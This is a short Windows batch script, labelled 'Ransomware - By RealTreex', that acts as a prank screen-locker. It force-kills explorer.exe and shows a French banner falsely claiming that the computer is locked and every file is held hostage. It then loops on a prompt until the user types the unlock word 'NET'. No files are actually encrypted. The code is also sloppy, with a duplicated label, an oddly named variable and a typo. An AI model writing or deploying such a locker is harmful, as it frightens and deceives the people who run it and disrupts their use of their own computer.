@echo off
title Ransomware - By RealTreex
:loop
color 4F
mode con: cols=80 lines=25
cls
echo.
echo ############################################################
echo #                                                          #
echo #   !! VOTRE ORDINATEUR EST VERROUILLÉ !!                 #
echo #                                                          #
echo #   Tous vos fichiers ont été pris en otage.#
echo #
echo #                                                          #
echo #   Pour récupérer l'accès, tapez le mot magique : NET    #
echo #                                                          #
echo ############################################################
echo.

taskkill /f /im explorer.exe
cls

:loop
echo You are in Ransomware Virus!
echo Enter code to Open Windows code
set /p code:=code:
if %code:%==error goto error
if %code:%==NET goto good

:error
echo Error!
goto loop

:good
start explorer
cls
echo You have epened Windows